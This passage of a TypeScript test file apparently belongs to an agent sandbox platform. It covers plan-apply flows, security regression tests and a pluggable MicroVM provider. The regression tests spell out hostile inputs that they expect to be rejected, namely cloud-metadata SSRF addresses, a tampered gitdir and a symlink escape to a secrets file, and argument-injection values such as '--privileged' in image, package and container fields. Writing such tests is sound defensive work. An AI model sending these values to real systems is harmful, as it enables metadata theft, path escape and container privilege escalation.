      const refined = (await refineRes.json()) as typeof planned;
      assert.ok(refined.plan.environment.spec.packages?.pip?.includes("duckdb"));

      // One-click apply creates Environment + Vault (when secret filled) + Skill + Agent atomically
      if (refined.plan.vaults[0]?.credentials[0]) {
        refined.plan.vaults[0].credentials[0].value = "postgres://ro:pw@internal:5432/bi";
      }
      const applyRes = await fetch(`${base}/api/agents/architect/apply`, {
        method: "POST",
        headers: jsonHeaders,
        body: JSON.stringify({ plan: refined.plan, buildImage: false }),
      });
      assert.equal(applyRes.status, 201);
      const applied = (await applyRes.json()) as {
        ok: boolean;
        agentId: string;
        environmentId: string;
        skillName: string | null;
        attachedVaultIds: string[];
      };
      assert.equal(applied.ok, true);
      assert.equal(applied.agentId, refined.plan.agent.id);
      assert.ok(applied.skillName);
      assert.ok(applied.attachedVaultIds.length >= 1);

      // Promote sandbox delta into Environment spec
      const fakeSbx = app.store.sandboxes.create({
        taskId: "task_promote_test",
        environmentId: applied.environmentId,
        provider: "docker",
        status: "paused",
        workspacePath: join(root, "workspaces", "task_promote_test"),
        vaultIds: [],
      });
      const promoRes = await fetch(`${base}/api/sandboxes/${fakeSbx.id}/promote`, {
        method: "POST",
        headers: jsonHeaders,
        body: JSON.stringify({
          packages: { apt: ["ripgrep"], pip: ["openpyxl"], npm: [] },
          rebuild: false,
        }),
      });
      assert.equal(promoRes.status, 200);
      const promo = (await promoRes.json()) as {
        environment: { spec: { packages?: { apt?: string[]; pip?: string[] } } };
      };
      assert.ok(promo.environment.spec.packages?.apt?.includes("ripgrep"));
      assert.ok(promo.environment.spec.packages?.pip?.includes("openpyxl"));
    } finally {
      await api.stop();
      await app.stop();
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("PR Review Security Regressions", () => {
  it("blocks hex IPv4-mapped IPv6, AWS IPv6 IMDS, link-local /10, and expanded loopback SSRF", () => {
    assert.equal(isLoopbackOrMetadataIp("::ffff:a9fe:a9fe"), true);
    assert.equal(isLoopbackOrMetadataIp("::ffff:169.254.169.254"), true);
    assert.equal(isLoopbackOrMetadataIp("::ffff:7f00:1"), true);
    assert.equal(isLoopbackOrMetadataIp("::ffff:127.0.0.1"), true);
    assert.equal(isLoopbackOrMetadataIp("fd00:ec2::254"), true);
    assert.equal(isLoopbackOrMetadataIp("0:0:0:0:0:0:0:1"), true);
    assert.equal(isLoopbackOrMetadataIp("fe9f::1"), true);
    assert.equal(isLoopbackOrMetadataIp("64:ff9b::169.254.169.254"), true);
    assert.equal(isPrivateIp("::ffff:0a00:0001"), true);
    assert.equal(isPrivateIp("fd12:3456::1"), true);
    assert.equal(domainMatchesAny("evil.com", ["*"]), false);
  });

  it("blocks worktree .git escape outside paths.repos and remote-worker symlink escape", () => {
    const root = makeTempDir();
    try {
      const reposDir = join(root, "repos");
      const bareRepo = join(reposDir, "demo.git");
      const wtMeta = join(bareRepo, "worktrees", "repo");
      const wtDir = join(root, "workspaces", "t1", "repo");
      const outsideDir = join(root, "secrets");
      mkdirSync(wtMeta, { recursive: true });
      mkdirSync(wtDir, { recursive: true });
      mkdirSync(outsideDir, { recursive: true });
      writeFileSync(join(bareRepo, "HEAD"), "ref: refs/heads/main\n");
      writeFileSync(join(wtDir, ".git"), `gitdir: ${wtMeta}\n`);
      assert.ok(detectWorktreeGitMirror(wtDir, reposDir)?.endsWith("demo.git"));

      // Tampering .git to point outside paths.repos MUST return null!
      writeFileSync(join(wtDir, ".git"), `gitdir: ${outsideDir}\n`);
      assert.equal(detectWorktreeGitMirror(wtDir, reposDir), null);

      // Remote worker symlink escape MUST throw!
      const remoteWs = join(root, "remote-ws");
      mkdirSync(remoteWs, { recursive: true });
      writeFileSync(join(outsideDir, "secret.txt"), "top-secret");
      symlinkSync(join(outsideDir, "secret.txt"), join(remoteWs, "escape.txt"));
      assert.throws(() => safeWorkspaceTarget(remoteWs, "escape.txt"), /escapes/i);
      assert.throws(() => safeWorkspaceTarget(remoteWs, "/work_evil"), /escapes/i);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("rejects vault kind downgrade without re-entering secret, '*' allowDomains, '..' fileName, and leading-dash images/pkgs", () => {
    const root = makeTempDir();
    try {
      const settings = new SettingsStore(root, null);
      settings.saveVault({
        id: "v-sec",
        name: "Sec",
        description: "",
        scope: "project",
        credentials: [
          {
            id: "tok",
            name: "Tok",
            kind: "env_proxy",
            envVar: "API_TOKEN",
            allowDomains: ["api.github.com"],
            value: "real_secret_abc",
          },
        ],
      });
      // Downgrading env_proxy -> env_direct without re-entering secret MUST fail!
      assert.throws(() =>
        settings.saveVault({
          id: "v-sec",
          name: "Sec",
          description: "",
          scope: "project",
          credentials: [
            {
              id: "tok",
              name: "Tok",
              kind: "env_direct",
              envVar: "API_TOKEN",
              allowDomains: [],
              value: "",
            },
          ],
        }),
      );
      // Wildcard '*' allowDomains & '..' fileName MUST fail schema validation!
      assert.throws(() =>
        settings.saveVault({
          id: "v-bad-wild",
          name: "Bad",
          description: "",
          scope: "project",
          credentials: [
            { id: "c1", name: "C1", kind: "env_proxy", envVar: "X", allowDomains: ["*"], value: "abc" },
          ],
        }),
      );
      assert.throws(() =>
        settings.saveVault({
          id: "v-bad-file",
          name: "Bad",
          description: "",
          scope: "project",
          credentials: [
            { id: "c1", name: "C1", kind: "secret_file", fileName: "..", allowDomains: [], value: "abc" },
          ],
        }),
      );
      // Leading dash in baseImage or package name MUST fail EnvironmentSpecSchema!
      assert.throws(() =>
        EnvironmentSpecSchema.parse({ baseImage: "--privileged" }),
      );
      assert.throws(() =>
        EnvironmentSpecSchema.parse({
          baseImage: "alpine:3.20",
          packages: { apt: ["--option=evil"], pip: [], npm: [] },
        }),
      );
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("localizes scenario blueprints, preserves BI write tools, forks reused envs on refine, extracts domains, and settles hung runners on timeout", async () => {
    const root = makeTempDir();
    try {
      const settings = new SettingsStore(root, null);
      const store = Store.open(join(root, "state.db"));
      const existingSpec = EnvironmentSpecSchema.parse({
        baseImage: "alpine:3.20",
        packages: { apt: ["python3", "jq"], pip: [], npm: [] },
        network: { policy: "none", allowDomains: [], allowCidrs: [] },
      });
      store.environments.upsert({
        id: "data-bi-airgap",
        name: "Data & BI",
        description: "Existing shared BI env",
        spec: existingSpec,
        specHash: computeEnvironmentHash(existingSpec),
      });
      const ctx = {
        settings,
        existingEnvironments: store.environments.list(),
        existingVaultIds: [],
        existingAgentIds: ["bi-analyst"],
        existingSkills: [],
      };

      // 1) Selecting BI blueprint in zh: deduplicates agent ID, reuses existing env, keeps _write/_edit!
      const bpRes = await generateAgentBlueprint({
        prompt: "",
        blueprintId: "bi-data-analyst",
        locale: "zh",
        ctx,
      });
      assert.equal(bpRes.source, "blueprint");
      assert.equal(bpRes.plan.agent.id, "bi-analyst-2");
      assert.ok(bpRes.plan.agent.tools.includes("_write"), "BI analyst must keep _write tool");
      assert.ok(/[\u4e00-\u9fff]/.test(bpRes.plan.rationale), "zh rationale expected");
      assert.equal(bpRes.plan.environment?.mode, "reuse");
      assert.equal(bpRes.plan.environment?.id, "data-bi-airgap");

      // 2) Refining reused env forks into a new custom ID so shared env is not overwritten
      const refined = await generateAgentBlueprint({
        prompt: "改成持久化容器并安装 duckdb",
        currentPlan: bpRes.plan,
        locale: "zh",
        ctx,
      });
      assert.equal(refined.plan.environment?.mode, "create");
      assert.notEqual(refined.plan.environment?.id, "data-bi-airgap");
      assert.equal(refined.plan.environment?.spec.lifecycle.mode, "persistent");
      assert.ok(refined.plan.environment?.spec.packages?.pip?.includes("duckdb"));

      // 3) Custom prompt extracts mentioned hostnames into allowDomains & avoids "只读数仓" false-positive
      const research = await generateAgentBlueprint({
        prompt: "帮我建一个竞品调研员，用 python3 和 curl 抓取 docs.stripe.com 和 openai.com 的文档变更，只读工作区",
        locale: "zh",
        ctx,
      });
      assert.equal(research.plan.agent.id, "research-analyst");
      assert.deepEqual(research.plan.agent.tools, ["_read", "_skill"]);
      assert.ok(research.plan.environment?.spec.network.allowDomains?.includes("docs.stripe.com"));
      assert.ok(research.plan.environment?.spec.network.allowDomains?.includes("openai.com"));

      // 4) defaultDockerRunner settles quickly on timeout even when grandchild holds stdout open
      const runner = defaultDockerRunner("sh");
      const t0 = Date.now();
      const timed = await runner(["-c", "sleep 30 & wait"], { timeoutMs: 250 });
      const elapsed = Date.now() - t0;
      assert.equal(timed.timedOut, true);
      assert.ok(elapsed < 3000, `Runner should settle promptly on timeout, took ${elapsed}ms`);

      // 5) Custom service prompt (Stripe + httpx + STRIPE_API_KEY + billing.dsn) builds custom Env, Vaults & Skill (NOT hijacked by BI offline preset)
      const stripeRes = await generateAgentBlueprint({
        prompt: "帮我建一个 Stripe 账单异常排查助手，用 python3 和 httpx 调用 api.stripe.com，需要配置 STRIPE_API_KEY（仅允许访问 api.stripe.com）以及只读数据库凭证文件 billing.dsn，只读本地工作区，写好详细的异常排查 Skill",
        locale: "zh",
        ctx,
      });
      assert.equal(stripeRes.plan.agent.id, "billing-triage");
      assert.deepEqual(stripeRes.plan.agent.tools, ["_read", "_skill"]);
      assert.equal(stripeRes.plan.environment?.spec.baseImage, "python:3.12-slim-bookworm");
      assert.equal(stripeRes.plan.environment?.spec.network.policy, "egress-allowlist");
      assert.ok(stripeRes.plan.environment?.spec.network.allowDomains?.includes("api.stripe.com"));
      assert.ok(stripeRes.plan.environment?.spec.packages?.pip?.includes("httpx"));
      const allCreds = stripeRes.plan.vaults.flatMap((v) => v.credentials);
      const stripeKey = allCreds.find((c) => c.envVar === "STRIPE_API_KEY");
      const dsnFile = allCreds.find((c) => c.fileName === "billing.dsn");
      assert.ok(stripeKey && stripeKey.kind === "env_proxy");
      assert.ok(stripeKey.allowDomains.includes("api.stripe.com"));
      assert.ok(dsnFile && dsnFile.kind === "secret_file");
      assert.ok(stripeRes.plan.skill?.body.includes("STRIPE_API_KEY"));
      assert.ok(stripeRes.plan.skill?.body.includes("/run/secrets/billing.dsn"));

      // 6) Real structured-JSON LLM path customizes Env, Vaults (stripping hallucinated secrets), agent.env & syncs allowDomains
      const mockLlm = createServer((_req, res) => {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(
          JSON.stringify({
            choices: [
              {
                message: {
                  content: JSON.stringify({
                    rationale: "Custom Go pprof & Prometheus perf specialist with intranet CIDR and proxy token.",
                    agent: {
                      id: "go-perf-expert",
                      description: "Analyzes Go pprof CPU/heap profiles and Prometheus latency metrics.",
                      systemPrompt: "Inspect Go pprof traces inside read-only /work and query Prometheus.",
                      model: "agent-strong",
                      tools: ["_read", "_skill"],
                      cli: { allowShell: true },
                      env: { PPROF_TOP_N: "20" },
                      memoryNamespaces: ["global", "agent:go-perf-expert"],
                    },
                    environment: {
                      mode: "create",
                      id: "go-pprof-env",
                      name: "Go Pprof & Graphviz",
                      description: "Go 1.22 with graphviz and jq.",
                      spec: {
                        kind: "docker",
                        baseImage: "golang:1.22-alpine",
                        packages: { apt: ["graphviz", "jq", "curl"], pip: [], npm: [] },
                        setupScript: "echo pprof-ready",
                        env: { CGO_ENABLED: "0" },
                        cliProbes: [{ name: "go", command: "go version", description: "Go CLI" }],
                        network: { policy: "intranet", allowDomains: [], allowCidrs: ["10.0.0.0/8"] },
                        resources: { cpu: 2, memoryMb: 1024, pidsMax: 128, diskGb: 10 },
                        lifecycle: { mode: "persistent", idlePauseSec: 600, warmPoolSize: 0 },
                      },
                    },
                    vaults: [
                      {
                        mode: "create",
                        id: "prom-vault",
                        name: "Prometheus Vault",
                        description: "Scoped Prometheus token",
                        scope: "project",
                        credentials: [
                          {
                            id: "prom-tok",
                            name: "Prometheus Token",
                            kind: "env_proxy",
                            envVar: "PROMETHEUS_TOKEN",
                            allowDomains: ["prom.internal.acme.com"],
                            value: "sk-hallucinated-must-be-stripped",
                          },
                        ],
                      },
                    ],
                    skill: {
                      name: "go-pprof-triage",
                      description: "Go CPU and heap profile analysis SOP.",
                      body: "# Go Pprof SOP\n1. Run `go tool pprof -top`.\n2. Correlate with Prometheus.",
                    },
                    recommendedTriggers: ["Generic Webhook", "Console Chat"],
                  }),
                },
              },
            ],
          }),
        );
      });
      await new Promise<void>((r) => mockLlm.listen(0, "127.0.0.1", () => r()));
      try {
        const port = (mockLlm.address() as { port: number }).port;
        settings.saveProvider({
          id: "mock-llm",
          name: "Mock LLM",
          protocol: "openai-compatible",
          baseUrl: `http://127.0.0.1:${port}/v1`,
          apiKey: "test-key",
          models: ["gpt-architect"],
        });
        settings.saveRouting({
          router: { providerId: "mock-llm", model: "gpt-architect" },
          agent: { providerId: "mock-llm", model: "gpt-architect" },
          profiles: {
            strong: { providerId: "mock-llm", model: "gpt-architect" },
          },
        });
        const llmRes = await generateAgentBlueprint({
          prompt: "做一个 Go 语言微服务性能分析专家，基于 golang:1.22，装 graphviz，配置 PROMETHEUS_TOKEN 走内网 10.0.0.0/8",
          locale: "zh",
          ctx,
        });
        assert.equal(llmRes.source, "llm");
        assert.equal(llmRes.plan.agent.id, "go-perf-expert");
        assert.equal(llmRes.plan.agent.env?.PPROF_TOP_N, "20");
        assert.equal(llmRes.plan.environment?.spec.baseImage, "golang:1.22-alpine");
        assert.equal(llmRes.plan.environment?.spec.setupScript, "echo pprof-ready");
        assert.ok(llmRes.plan.environment?.spec.network.allowDomains?.includes("prom.internal.acme.com"));
        assert.equal(llmRes.plan.vaults[0]?.credentials[0]?.value, "", "LLM hallucinated secret MUST be stripped");
        assert.equal(llmRes.plan.skill?.name, "go-pprof-triage");
      } finally {
        mockLlm.close();
      }

      store.close();
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("Pluggable SandboxProvider SPI (MicroVM, K8s & OCI RuntimeClass)", () => {
  it("plugs a custom MicroVM SandboxProvider into RuntimeManager with zero core changes and passes Docker runtimeClass", async () => {
    const root = makeTempDir("osa-spi-");
    const paths = new DataPaths(root);
    const store = Store.open(join(root, "state.db"));
    const settings = new SettingsStore(root, null);
    const events = new EventBus(store.db);

    const dockerArgsSeen: string[][] = [];
    const mockDockerRunner = async (args: string[]) => {
      dockerArgsSeen.push(args);
      if (args[0] === "version") return { code: 0, stdout: "24.0.2\n", stderr: "" };
      if (args[0] === "ps") return { code: 0, stdout: "", stderr: "" };
      if (args[0] === "image" && args[1] === "inspect") return { code: 0, stdout: "sha256:ok\n", stderr: "" };
      if (args[0] === "run") return { code: 0, stdout: "cid_kata_123\n", stderr: "" };
      if (args[0] === "inspect") return { code: 0, stdout: "running\n", stderr: "" };
      return { code: 0, stdout: "ok\n", stderr: "" };
    };

    // Simulated Firecracker MicroVM provider implementing SandboxProvider SPI
    const vmStates = new Map<string, { state: LiveSandboxState; taskId: string; sbxId: string; envId: string }>();
    const vmFiles = new Map<string, string>([["README.md", "hello from microvm"]]);
    const microvmProvider: SandboxProvider = {
      kind: "microvm",
      displayName: "Firecracker MicroVM",
      egressProxyHost: "169.254.1.1",
      capabilities: {
        supportsImageBuild: false,
        workspaceTransport: "remote-rpc",
        supportsReadOnlyMount: true,
        supportsPauseResume: true,
        supportsSnapshots: true,
        supportsWarmPool: false,
        supportsDeltaInspect: false,
        supportsReconcile: true,
        isolationLevel: "microvm",
      },
      async checkHealth() {
        return { available: true, version: "firecracker-1.9.0", metadata: { kvm: true } };
      },
      async provision(req) {
        assert.equal(req.environment.spec.providerConfig?.vcpu, 2);
        assert.equal(req.environment.spec.providerConfig?.kernelImage, "vmlinux-6.1");
        const instanceRef = `fc-vm-${req.sandboxId}`;
        vmStates.set(instanceRef, {
          state: "running",
          taskId: req.taskId,
          sbxId: req.sandboxId,
          envId: req.environment.id,
        });
        return {
          instanceRef,
          workerId: "kvm-host-01",
          image: req.environment.spec.baseImage,
          capabilities: [{ name: "python3", available: true, output: "Python 3.12", checkedAt: new Date().toISOString() }],
        };
      },
      async exec(req) {
        return { exitCode: 0, output: `microvm-exec:${req.handle.instanceRef}:${req.command}`, timedOut: false };
      },
      async inspectState(handle) {
        return vmStates.get(handle.instanceRef)?.state ?? "missing";
      },
      async pause(handle) {
        const entry = vmStates.get(handle.instanceRef);
        if (entry) entry.state = "paused";
      },
      async resume(handle) {
        const entry = vmStates.get(handle.instanceRef);
        if (entry) entry.state = "running";
      },
      async destroy(handle) {
        vmStates.delete(handle.instanceRef);
      },
      async fsOperation(_handle, op) {
        if (op.kind === "fs_read") {
          return { content: vmFiles.get(String(op.params.path)) ?? "" };
        }
        if (op.kind === "fs_write") {
          vmFiles.set(String(op.params.path), String(op.params.content ?? ""));
          return { ok: true };
        }
        return { ok: true };
      },
      async listManagedInstances() {
        return [...vmStates.entries()].map(([instanceRef, info]) => ({
          instanceRef,
          sandboxId: info.sbxId,
          taskId: info.taskId,
          environmentId: info.envId,
          state: info.state,
          image: "alpine:3.20",
          workerId: "kvm-host-01",
        }));
      },
    };

    const runtime = new RuntimeManager(store, paths, settings, events, {
      dockerRunner: mockDockerRunner,
      extraProviders: [microvmProvider],
    });
    await runtime.start();
    try {
      // 1) Provider registry exposes docker, remote, and plugged microvm with capabilities
      const providers = runtime.listProviders();
      assert.ok(providers.some((p) => p.kind === "docker" && p.capabilities.isolationLevel === "container"));
      assert.ok(providers.some((p) => p.kind === "remote" && p.capabilities.workspaceTransport === "remote-rpc"));
      const vmDesc = providers.find((p) => p.kind === "microvm");
      assert.ok(vmDesc?.health.available);
      assert.equal(vmDesc?.capabilities.isolationLevel, "microvm");
      assert.equal(vmDesc?.capabilities.supportsSnapshots, true);

      // 2) Provision, exec, remoteFs, pause/resume, prompt & reconcile on MicroVM without core changes!
      const vmSpec = EnvironmentSpecSchema.parse({
        kind: "microvm",
        baseImage: "alpine:3.20",
        network: { policy: "egress-allowlist", allowDomains: ["api.github.com"] },
        lifecycle: { mode: "persistent", idlePauseSec: 300 },
        providerConfig: { vcpu: 2, kernelImage: "vmlinux-6.1", virtiofs: false },
      });
      store.environments.upsert({
        id: "fc-sandbox",
        name: "Firecracker Sandbox",
        description: "MicroVM isolated runtime",
        spec: vmSpec,
        specHash: computeEnvironmentHash(vmSpec),
      });
      assert.equal(runtime.usesRemoteWorkspace("fc-sandbox"), true);

      const wsDir = join(root, "ws-vm");
      mkdirSync(wsDir, { recursive: true });
      const task = store.tasks.insert({
        ownerId: "u1",
        objective: "Run inside MicroVM",
        workspacePath: wsDir,
        originTriggerId: "trg_vm_1",
        definition: {
          id: "vm-agent",
          description: "Runs in MicroVM",
          systemPrompt: "Test",
          model: "agent",
          tools: ["_read", "_write", "_edit"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "fc-sandbox",
        },
      });
      const sbx = await runtime.ensureTaskSandbox(task);
      assert.ok(sbx);
      assert.equal(sbx.provider, "microvm");
      assert.equal(sbx.workerId, "kvm-host-01");
      assert.ok(sbx.instanceRef?.startsWith("fc-vm-"));

      const execRes = await runtime.execInSandbox(sbx, { command: "uname -a" });
      assert.equal(execRes.exitCode, 0);
      assert.ok(execRes.output.includes("microvm-exec:fc-vm-"));

      const readRes = (await runtime.remoteFs(sbx, "fs_read", { path: "README.md" })) as { content: string };
      assert.equal(readRes.content, "hello from microvm");

      const paused = await runtime.pauseSandbox(sbx.id);
      assert.equal(paused.status, "paused");
      const resumed = await runtime.resumeSandbox(sbx.id);
      assert.equal(resumed.status, "running");

      const prompt = runtime.runtimePromptForTask(task);
      assert.ok(prompt.includes("Firecracker MicroVM (microvm)"));

      const rec = await runtime.reconcileOnStartup();
      assert.equal(rec.reattached, 1);

      await assert.rejects(() => runtime.inspectSandboxDelta(sbx.id), /does not support delta inspection/i);

      // 3) Docker providerConfig.runtimeClass passes `--runtime kata` cleanly
      const kataSpec = EnvironmentSpecSchema.parse({
        kind: "docker",
        baseImage: "alpine:3.20",
        network: { policy: "none" },
        providerConfig: { runtimeClass: "kata" },
      });
      store.environments.upsert({
        id: "docker-kata",
        name: "Docker Kata MicroVM",
        description: "OCI container backed by Kata runtimeClass",
        spec: kataSpec,
        specHash: computeEnvironmentHash(kataSpec),
      });
      const kataTask = store.tasks.insert({
        ownerId: "u1",
        objective: "Run with Kata runtimeClass",
        workspacePath: wsDir,
        originTriggerId: "trg_kata_1",
        definition: {
          id: "kata-agent",
          description: "Kata agent",
          systemPrompt: "Test",
          model: "agent",
          tools: ["_read"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "docker-kata",
        },
      });
      await runtime.ensureTaskSandbox(kataTask);
      const runCall = dockerArgsSeen.find((a) => a[0] === "run");
      assert.ok(runCall, "expected docker run invocation");
      const rtIdx = runCall!.indexOf("--runtime");
      assert.ok(rtIdx > 0 && runCall![rtIdx + 1] === "kata");

      // 4) Unregistered provider kind (e.g. "k8s" before K8s plugin registered) fails cleanly with 501
      const k8sSpec = EnvironmentSpecSchema.parse({
        kind: "k8s",
        baseImage: "alpine:3.20",
        providerConfig: { namespace: "osa-sandboxes", runtimeClassName: "kata-fc" },
      });
      store.environments.upsert({
        id: "k8s-future",
        name: "Future K8s",
        description: "Unregistered K8s provider",
        spec: k8sSpec,
        specHash: computeEnvironmentHash(k8sSpec),
      });
      await assert.rejects(() => runtime.buildEnvironment("k8s-future"), /not installed\/registered/i);

      // 5) Invalid providerConfig.runtimeClass MUST fail closed (never silently downgrade to runc)
      const badRuntimeSpec = EnvironmentSpecSchema.parse({
        kind: "docker",
        baseImage: "alpine:3.20",
        network: { policy: "none" },
        providerConfig: { runtimeClass: "--privileged" },
      });
      store.environments.upsert({
        id: "docker-bad-rt",
        name: "Bad RuntimeClass",
        description: "Should fail closed",
        spec: badRuntimeSpec,
        specHash: computeEnvironmentHash(badRuntimeSpec),
      });
      const badTask = store.tasks.insert({
        ownerId: "u1",
        objective: "Fail closed on bad runtimeClass",
        workspacePath: wsDir,
        originTriggerId: "trg_bad_rt",
        definition: {
          id: "bad-rt-agent",
          description: "Bad runtimeClass",
          systemPrompt: "Test",
          model: "agent",
          tools: ["_read"],
          cli: { allowShell: true },
          skills: [],
          environmentId: "docker-bad-rt",
        },
      });
      await assert.rejects(
        () => runtime.ensureTaskSandbox(badTask),
        /Invalid Docker providerConfig\.runtimeClass/i,
      );

      // 6) Invalid instanceRef / containerId with leading dash MUST be rejected by DockerRuntimeWorker
      await assert.rejects(
        () => runtime.docker.pause("--force"),
        /Invalid container reference/i,
      );
    } finally {
      await runtime.close();
      store.close();
      rmSync(root, { recursive: true, force: true });
    }
  });
});

// Keep createServer referenced cleanly if unused in future expansion
void createServer;
